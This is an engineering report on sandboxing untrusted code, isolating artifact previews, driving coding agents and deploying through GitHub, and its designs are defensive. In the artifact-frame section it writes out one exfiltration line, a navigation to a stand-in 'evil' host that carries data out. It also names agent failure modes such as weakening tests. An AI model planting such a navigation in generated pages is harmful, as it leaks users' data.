# Report 7: sandboxes, artifacts, coding agents, GitHub and deploys, software factory

Checked 24 December 2026. Marks: **[V]** I read the source or doc, **[C]** a vendor claims it, **[M]** my view.

## Recommendation

| Question | Pick | Runner-up |
| --- | --- | --- |
| Sandbox, managed | **Vercel Sandbox** (`@vercel/sandbox` 5.4.1) | **E2B** (same SDK as its self-hosted form) |
| Sandbox, self-hosted on a plain VPS | **Docker with the gVisor runtime (`runsc`)**, driven by a separate runner service | A second machine with KVM running **E2B Embed** (or microsandbox, still beta) |
| Small code (a calculation, a data transform) | **quickjs-emscripten** in a worker, with memory and time limits | just-bash for shell-like file work, not as a security boundary |
| Artifacts | **Data kinds drawn by our code; executable kinds in a double sandboxed iframe with no network** | Sandpack (what LibreChat uses) |
| Coding agent | **Our own agent loop whose file and shell tools act on the sandbox** | **OpenCode** inside the sandbox over ACP |
| GitHub | **GitHub App**, short installation tokens, commit over the API | User access token of the same App |
| Deploy | **The platform's Git integration**: the pull request gives a preview, a person's merge deploys | Platform API, only where no Git integration exists |

**The honest self-hosting answer [M].** A plain runc container, however hardened, shares the host kernel. It is acceptable for one trusted owner running their own tasks, and not for strangers' code. gVisor puts a userspace kernel between the code and the host, and its `systrap` platform runs inside an ordinary VM without KVM [V]. It is the best honest option on a cheap VPS. It is weaker than a microVM and costs performance on syscall-heavy work such as `npm install` [M, not measured]. A template must ship with sandboxed code **off** until `runsc` (or another driver) is configured, and must refuse to fall back to runc silently.

### One function shape for both

```ts
openSandbox({ key, image, ports, limits: { cpus, memoryMb, idleMs },
              network: { allow: string[], inject: { host, headers }[] } }): Promise<Box>

Box = {
  exec(argv, { cwd, env, timeoutMs, signal, onOutput }): Promise<{ code, stdout, stderr }>
  start(argv, { cwd, env }): Promise<{ kill() }>      // dev server
  readFile(path): Promise<Uint8Array | null>
  writeFiles([{ path, data }]): Promise<void>
  url(port): Promise<string>
  stop(): Promise<void>      // files kept
  destroy(): Promise<void>
}
```

One named place (`lib/sandbox.ts`) with two drivers, chosen by env. The house rule against swap layers does not apply: both implementations ship. Keep `key` (per thread or run) as the only identity, store no provider IDs in domain tables, and copy deliverables to Postgres or object storage before `stop()`. `inject` is native on Vercel and E2B; the self-hosted driver does it in its own egress proxy.

## Comparison: sandboxes

Price is compute only, per hour, at list price. "2+4" means 2 vCPU busy the whole hour with 4 GB.

| Option | Isolation | Start | Price | Longest run | Save and resume | Network rules | Preview port | Self-host: no KVM / KVM |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| Vercel Sandbox | Firecracker [V] | not checked | $0.128/active vCPU-h + $0.0212/GB-h; 2+4 = $0.34, mostly idle about $0.11 | 45 min Hobby, 24 h Pro per session; unlimited by resume [V] | Filesystem, automatic; snapshots expire 30 days after last use [V] | allow/deny, domains, CIDR, header injection, forward proxy [V] | yes, up to 15 [V] | no / no |
| E2B | Firecracker [V] | "resume from snapshot" [C] | $0.050/vCPU-h + $0.016/GiB-h; 2+4 = $0.166 [V]; Pro $150/month | 1 h Hobby, 24 h Pro; pause resets [V] | Memory and files, kept indefinitely [V] | allowOut/denyOut, domains, header transforms, stored secrets [V] | yes, `port-id.domain` [V] | no / yes (Embed) |
| Cloudflare Containers + Sandbox SDK 1.0.3 | microVM per instance [V] | not checked | $0.072/active vCPU-h + $0.009/GiB-h + disk; $5/month plan [V] | sleeps when idle; you write the lifecycle | Filesystem snapshot, public beta, 20 GB, 30 days, tied to image [V] | internet off plus Worker interception [V] | through your Worker [V] | no / no |
| Fly Sprites (`@fly/sprites` 0.3.0) | hardware VM [C] | suspend/wake [V], time not checked | $0.0385/CPU-h + $0.022/GB-h on actual use; 2+4 = $0.16 [V] | persistent; sleeps after 30 s idle [V] | Disk, checkpoints, forks; suspend keeps memory [V] | host-enforced egress; Connectors hold tokens [V] | per-service URLs [V] | no / no |
| Modal (`modal` 0.12.1) | gVisor (VM runtime also offered) [V] | "1-2 s" for containers [C] | $0.142 per physical core-h (2 vCPU) [V]; memory rate not confirmed | 24 h [C, not confirmed] | FS snapshot 30 days default, memory snapshot 7 days [V] | block_network, domain/CIDR, secret injection [V] | yes (not checked) | no / no |
| Daytona (`@daytona/sdk` 2.19.0) | not checked | "under 90 ms" [C] | not checked | | snapshots [C] | | | open source **frozen** [V] |
| microsandbox 0.8.7 | libkrun microVM | "under 100 ms" [C] | your server | yours | yes (checkpoints) | egress rules, secrets never enter the VM [C] | yes (not checked) | no / yes (Linux KVM or Apple Silicon) |
| Firecracker itself | microVM | ms [C] | your server | yours | snapshots | you build it | you build it | no / yes |
| Docker + gVisor | userspace kernel | about container start [M] | your server | yours | volume or commit | you build it (internal network + proxy) | you build it | **yes** / yes |
| Docker hardened (runc) | shared kernel | under 1 s [M] | your server | yours | volume | same | same | yes / yes |
| just-bash 3.6.5 | simulated shell in your process | none | 0 | the request | virtual FS | off unless enabled [C] | no | yes (a library) |
| QuickJS (WASM) 0.32.0 | WASM memory boundary | ms [M] | 0 | the request | none | none unless you expose it | no | yes |
| isolated-vm 7.0.3 | V8 isolate | ms | 0 | the request | none | none unless exposed | no | yes; **maintenance mode** |
| WebContainers (`@webcontainer/api` 1.6.4) | the visitor's browser tab | seconds [C] | licence fee | tab | browser | browser | in-page | licence needed |

## Sandbox details

- **Vercel** [V]: [pricing and limits](https://vercel.com/docs/sandbox/pricing) (updated 16 Dec), [firewall](https://vercel.com/docs/sandbox/concepts/firewall), [persistence](https://vercel.com/docs/sandbox/concepts/persistent-sandboxes). Default is **allow all**; always pass a policy. The doc itself warns: a domain allow list matches SNI only, so domain fronting works unless a transform pins `Host`; an allowed CIDR bypasses domain filtering and brokering; a catch-all `*` lets connections without SNI pass. Apache-2.0 SDK, 14 dependencies, needs a Vercel account. Easy to leave behind the shape above.
- **E2B** [V]: [runtime repo](https://github.com/e2b-dev/runtime) (formerly `infra`, Apache-2.0), [billing](https://e2b.dev/docs/billing), [internet access](https://e2b.dev/docs/sandbox/internet-access). The Nomad/Terraform self-host path was **retired in September 2026**; [E2B Embed](https://github.com/e2b-dev/runtime/blob/main/self-host.md) is one node, needs KVM, changes host kernel and network settings (use a dedicated host), serves plain HTTP. Internet is open by default. SDK `e2b` 2.68.0, MIT, 9 dependencies.
- **Daytona** [V]: the [repo](https://github.com/daytonaio/daytona) says development moved to a private codebase in June 2026; no more updates or security fixes; archived. Do not build on the open-source form.
- **Cloudflare** [V]: [overview](https://developers.cloudflare.com/sandbox/), [pricing](https://developers.cloudflare.com/containers/platform/pricing/), [snapshots](https://developers.cloudflare.com/containers/guides/snapshots/). SDK 1.0 (Oct 2026) changed the model: you now write the Durable Object that owns lifetime, network and state. Only usable from a Worker. A critical advisory (26 Oct 2026) concerned trusted CAs in the SDK's container images.
- **microsandbox** [V]: [repo](https://github.com/superradcompany/microsandbox), "still beta software". Four advisories between 14 Nov and 7 Dec 2026, one high (guest-controlled disk journal exposes host files in snapshots).
- **gVisor** [V]: [platforms](https://gvisor.dev/docs/architecture_guide/platforms/): `systrap` is the better choice inside a VM.
- **Docker** [V]: runc had high-severity escapes on [2026-12-18](https://github.com/opencontainers/runc/security/advisories) (shared volume, symlinks) and 2026-11-12. Patch the host; do not share volumes between sandboxes.
- **KVM on cheap servers** [V]: [Hetzner's FAQ](https://docs.hetzner.com/cloud/servers/faq/) says nested virtualisation is not possible on cloud servers. So a CX-class VPS cannot run Firecracker, E2B Embed or microsandbox. A dedicated Hetzner server can [M]. netcup, OVH and others: not verified. **This contradicts your note** `linux-test-hosts-sandboxes-and-stores-2026.md`, which says the Hetzner box can run Firecracker and Cloud Hypervisor later. It confirms that note's OrbStack limit (no nested KVM) only by citation, not by my test.
- **WebContainers** [V]: [commercial use](https://webcontainers.io/enterprise) needs a licence for production, for-profit API use; needs cross-origin isolation headers. Not for a copyable template. `bolt.new` has not been pushed since December 2024.
- **just-bash** [V]: "beta software"; high advisory 15 Sep 2026 (sandbox escape via hard links in `ReadWriteFs`); 22 MB unpacked, 16 dependencies. Apache-2.0 on npm.
- **isolated-vm** [V]: maintenance mode; **critical** advisory 7 Aug 2026 (memory corruption reachable from guest). Do not use it as the boundary.

### Self-hosted driver, minimum bar [M]

A runner service alone holds the Docker socket (never mounted into the app), takes only the verbs above, and builds the container flags itself. Flags: `--runtime=runsc`, non-root user, `--cap-drop=ALL`, `no-new-privileges`, read-only root plus a size-limited workspace, `--pids-limit`, memory and CPU limits, an `internal` network whose only other member is the egress proxy, no host mounts, no metadata address, wall-clock kill and idle reaper, disk quota. Preview goes through Caddy to `<random>.preview-domain`, on a different registrable domain from the app. Better still, the runner sits on a second small VPS. `dockerode` 5.0.1 (6 dependencies) or plain HTTP to the Engine API.

## Keeping secrets out

1. The sandbox gets **no** long-lived secret, not even in env. Every provider above with injection does it at the egress: Vercel `transform`, E2B `rules.transform`, Modal secret injection, Cloudflare Worker interception, Sprites Connectors, microsandbox secrets [V/C].
2. Default `deny-all`. Open the package registry during install, then close it before running untrusted code (Vercel's own advice [V]; policies can change on a running sandbox on Vercel and Modal).
3. Model calls from an agent inside a sandbox go to the app's LLM proxy with a per-run token that has a budget and expiry. That also gives usage tracking.
4. An allow list is not an exfiltration barrier: an allowed host such as GitHub accepts an attacker's own token [M]. Inject on narrow method and path matches and reject the rest.
5. Git credentials never enter the sandbox: the host reads the changed files out and commits them over the API.

## Artifact preview design

### What runs where

| Kind | Rendered by | Frame |
| --- | --- | --- |
| Markdown | `react-markdown` 10.1.0 without raw HTML; remote images blocked or proxied (image URLs are the classic leak) | none |
| Table / data | our component from JSON rows | none |
| Chart | a small declarative spec we validate with Zod and draw as SVG | none |
| SVG | `<img src="blob:…">`, so no script runs | none |
| HTML, React, Mermaid | the frame below | two iframes |

### The frame

- `GET {ARTIFACT_ORIGIN}/frame` is one static shell. Embed with `sandbox="allow-scripts"` and **never** add `allow-same-origin`, `allow-top-navigation`, `allow-popups-to-escape-sandbox` or `allow-forms`.
- Response header, so it holds even when opened directly:
  `Content-Security-Policy: sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline' <ARTIFACT_ORIGIN>; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'; form-action 'none'; base-uri 'none'; frame-src 'none'; frame-ancestors <APP_ORIGIN>`
- The shell puts the artifact into an inner `srcdoc` iframe (also `allow-scripts` only). It inherits the shell's CSP, and the shell's `frame-src` governs where the inner frame may navigate. Without this layer, `location = 'https://evil/?d=…'` is a way out that CSP on a single frame does not close [M: verify with a Playwright test in all three engines].
- One domain only (self-host default): the `sandbox` directive and attribute already give an opaque origin. A separate **registrable** domain is the hardening step, one Caddy block; recommend it for any product with other users' content.
- Bridge: `postMessage` only. Parent accepts messages only when `event.source` is its frame, parses with Zod, and treats all of it as hostile. The origin is opaque, so send with `'*'` and never send secrets or tokens. Message types: `ready`, `render`, `resize`, `error` (fed back to the model for repair), `save-request` and `ask` (each needs a visible user click; no tool call ever runs straight from an artifact).
- React: compile JSX on the server, allow a fixed vendored import list served from the artifact origin, tell the model the list. No CDN, so no network. Cost: fewer libraries than Claude artifacts.
- What it does not stop [M]: CPU burn and fake login screens (label the frame, give a stop button); WebRTC, which I could not confirm any browser lets CSP block (the CSP3 `webrtc` directive exists in the spec [V]); DNS prefetch. So promise "cannot read the app or its session", not "cannot send anything out".

### Versions, editing, files

`artifact(id, thread_id, kind, title)` and `artifact_version(artifact_id, n, content, author, message_id)`, append only. The model edits with exact `old_string`/`new_string`; a user edit is a new version; restore copies an old version forward. Large blobs go to storage.

Data files: CSV with `papaparse` 5.7.2 in a worker, first N rows, virtualised; escape leading `= + - @` on export. Parquet with `hyparquet` 1.35.3 (range reads, small). PDF with pdf.js on a worker, not the browser plugin [M]. Uploaded HTML or SVG is never served inline from the app origin: `Content-Disposition: attachment`, `nosniff`.

### Prior art and known failures

- [MCP Apps spec 2026-01-26](https://github.com/modelcontextprotocol/ext-apps/blob/main/specification/2026-01-26/apps.mdx) [V] requires a sandbox proxy on a **different origin** with `allow-scripts allow-same-origin`, default `connect-src 'none'`. If the agent template hosts MCP Apps, that needs the second origin; do not reuse the artifact frame's flags blindly.
- LibreChat renders artifacts with CodeSandbox's Sandpack, whose bundler can be self-hosted [V, docs]. It is a third-party service by default.
- Claude, ChatGPT: they use separate content domains (`claudeusercontent.com` answers) [M; I did not inspect their frame CSP].
- LibreChat advisories: stored XSS in markdown artifact preview (June 2026), XSS via chat import and mcp-ui (17 Nov 2026), artifact-edit ReDoS. Open WebUI: **critical, 17 Dec 2026**, previewed pages reached the terminal server API by path traversal [V, GitHub advisories]. Lesson: the preview origin must reach no API at all.

## Coding agents

| Agent | Licence and terms | How to drive | Providers |
| --- | --- | --- | --- |
| Claude Agent SDK 0.3.357 / Claude Code 2.1.357 | proprietary, Anthropic Commercial Terms | TS SDK, JSON stream, [ACP adapter](https://github.com/agentclientprotocol/claude-agent-acp) 0.119.2 | Anthropic, Bedrock, Vertex, Foundry |
| Codex 0.180.0 | Apache-2.0 [V] | `codex exec --json`, app-server (JSON-RPC), `codex-acp` adapter, `codex-sdk` | OpenAI first; API key or ChatGPT sign-in |
| OpenCode 1.19.6 | MIT | HTTP server API, native `opencode acp` | many |
| pi (`@earendil-works/pi-coding-agent` 1.11.0) | MIT | JSON and RPC modes, TS SDK; ACP through a third-party adapter | many; 23 dependencies, 26 MB |

- **Claude terms** [V, [legal page](https://code.claude.com/docs/en/legal-and-compliance)]: a product may not offer claude.ai login or route users' subscription credentials itself. For **running Claude Code in your product**: binary unmodified, its sign-in methods not removed, and "Customers may not pay for, resell, or intermediate Claude usage on their end users' behalf": each end user brings their own key or plan. The Agent SDK page separately says Commercial Terms cover powering your own products for end users. Because the SDK runs the Claude Code binary, whether a factory billing its users for Claude tokens through the SDK is allowed needs a legal read. Do not make Claude Code the built-in agent of a template.
- **ACP** [V]: only stdio is defined; a remote HTTP transport is still a proposal ([transports](https://agentclientprotocol.com/protocol/v1/transports)). So driving an agent in a remote sandbox needs a tiny process inside it that relays stdio or a JSON event stream.
- **Why our own loop by default** [M]: model keys and Git stay outside; any provider works; approvals, tracing and limits are the ones the agent template already has; no interactive stdio across providers. Cost: we maintain file-edit and search tools, and a mature coding agent will likely write better code.
- Never give a sandboxed agent the repository's own project config blindly: Codex's docs warn that project-defined MCP servers can run outside its sandbox [V].

## GitHub and deploys

- **GitHub App, not OAuth** [V]: installation tokens live 1 hour and can be narrowed to chosen repositories and permissions ([docs](https://docs.github.com/en/apps/creating-github-apps/authenticating-with-a-github-app/generating-an-installation-access-token-for-a-github-app)). New stateless token format rolling out since April 2026: do not assume 40 characters.
- Permissions: Metadata read, Contents write, Pull requests write. Administration write **only** to create repositories (ask separately, or let the person create it). Never Workflows (this also matches the no-GitHub-Actions rule).
- Repository creation: `POST /orgs/{org}/repos` and `/generate` from a template take installation tokens. The [permissions table](https://docs.github.com/en/rest/authentication/permissions-required-for-github-apps) also lists `POST /user/repos` for installation tokens; I doubt it for personal accounts, test it, fallback is a user access token.
- No clone needed: create the branch ref, then GraphQL `createCommitOnBranch` (files as base64, `expectedHeadOid`), then open the pull request. Commits made this way are **signed by GitHub and shown verified** [V, [schema](https://docs.github.com/public/fpt/schema.docs.graphql)]. File-mode changes and very large payloads need the Git Data API; limits not checked. `octokit` 5.0.7, or plain `fetch` with a JWT signed by WebCrypto (fewer dependencies) [M].
- **Deploy** [M]: connect the repository to the user's Vercel, Netlify, Cloudflare, Coolify or Dokploy once. Branch gives a preview, merge deploys. The app stores no deploy token and "a person says yes" is the merge itself. Where an API is needed: Vercel REST with a token or OAuth integration, Netlify OAuth2 or zip deploy, Coolify token, Dokploy `x-api-key` [V that these exist; scopes not compared].
- **Vercel for Platforms** [V, docs exist] is for hosting many users' apps under your account. Out of scope unless the product is a hosting service; the same goes for Cloudflare Workers for Platforms.

## Software factories

| Project | State [V] | Shape |
| --- | --- | --- |
| [cloudflare/vibesdk](https://github.com/cloudflare/vibesdk) MIT, 5.5k stars, active | agent loop with build, deploy preview, read browser console, repair | needs Workers Paid + Workers for Platforms |
| [vercel-labs/coding-agent-template](https://github.com/vercel-labs/coding-agent-template) 1.8k, last push Aug 2026, no SPDX licence detected | picks Claude Code, Codex, OpenCode and others; runs in Vercel Sandbox (5 min to 5 h); makes branches | Vercel only |
| [vercel-labs/open-agents](https://github.com/vercel-labs/open-agents) MIT, 5.9k | not read |  |
| [dyad-sh/dyad](https://github.com/dyad-sh/dyad) 22.7k | desktop, local; Apache-2.0 except `src/pro/` | not a server |
| [firecrawl/open-lovable](https://github.com/firecrawl/open-lovable) MIT, 29k, last push Oct 2026 | Vercel Sandbox or E2B | cloning demo |
| [stackblitz-labs/bolt.diy](https://github.com/stackblitz-labs/bolt.diy) MIT | WebContainers | licence trap above |

### Minimal honest flow [M]

1. **Plan.** Model writes scope, files and acceptance checks. Person approves. Budget (tokens, money, wall time, repair rounds, say 3) fixed here.
2. **Build.** Sandbox from a prebuilt image of one of our templates, dependencies already installed, network closed except the model proxy.
3. **Check.** The **harness**, not the model, runs the template's `check`, build, and a Playwright smoke test that fails on console errors and takes screenshots. Verdict comes from exit codes. A diff that touches check scripts, test config, lockfile, CI or env files is flagged and needs a person; new tests are reported separately from old ones.
4. **Review.** A second model sees only the task and the diff, not the builder's explanation.
5. **Pull request.** The host validates paths and sizes, scans for secrets, commits over the API. Body lists what ran, what failed, what was not checked, cost. Red checks mean a draft PR that says so.
6. **Deploy.** The platform builds a preview; a person merges.

Likely failures [M, no primary study read]: checks pass while the UI is wrong; the agent weakens a test; repair loops burn the budget; dependency installs time out; instructions hidden in repository or web content. **Cost per task: no trustworthy figure found.** Sandbox compute is small (Vercel's own examples: 5 minutes at 2 vCPU about $0.009, 30 minutes at 4 vCPU about $0.11 [V]); model tokens will dominate [M]. Measure it per run from day one.

## Not verified

- Start times: nothing measured; all are claims or my estimates.
- gVisor's real overhead for `npm install` and builds, and Bun/Node compatibility under it. Test before committing.
- Whether `@vercel/sandbox`, `e2b`, `dockerode` run cleanly on Bun 1.5.
- Vercel Sandbox start time; interactive stdin across providers; Daytona hosted pricing and terms; Modal memory rate, max lifetime, port exposure; Sprites isolation technology and maturity; Fly Machines (not researched).
- KVM on netcup, OVH and other hosts.
- The nested-frame navigation block and WebRTC behaviour per browser.
- Claude and ChatGPT artifact frame policies.
- Whether Claude's "no intermediating usage" rule reaches Agent SDK products.
- `createCommitOnBranch` size limits; installation-token repository creation on personal accounts.
- What fails and what it costs in commercial app builders (Lovable, v0, Bolt): not researched.
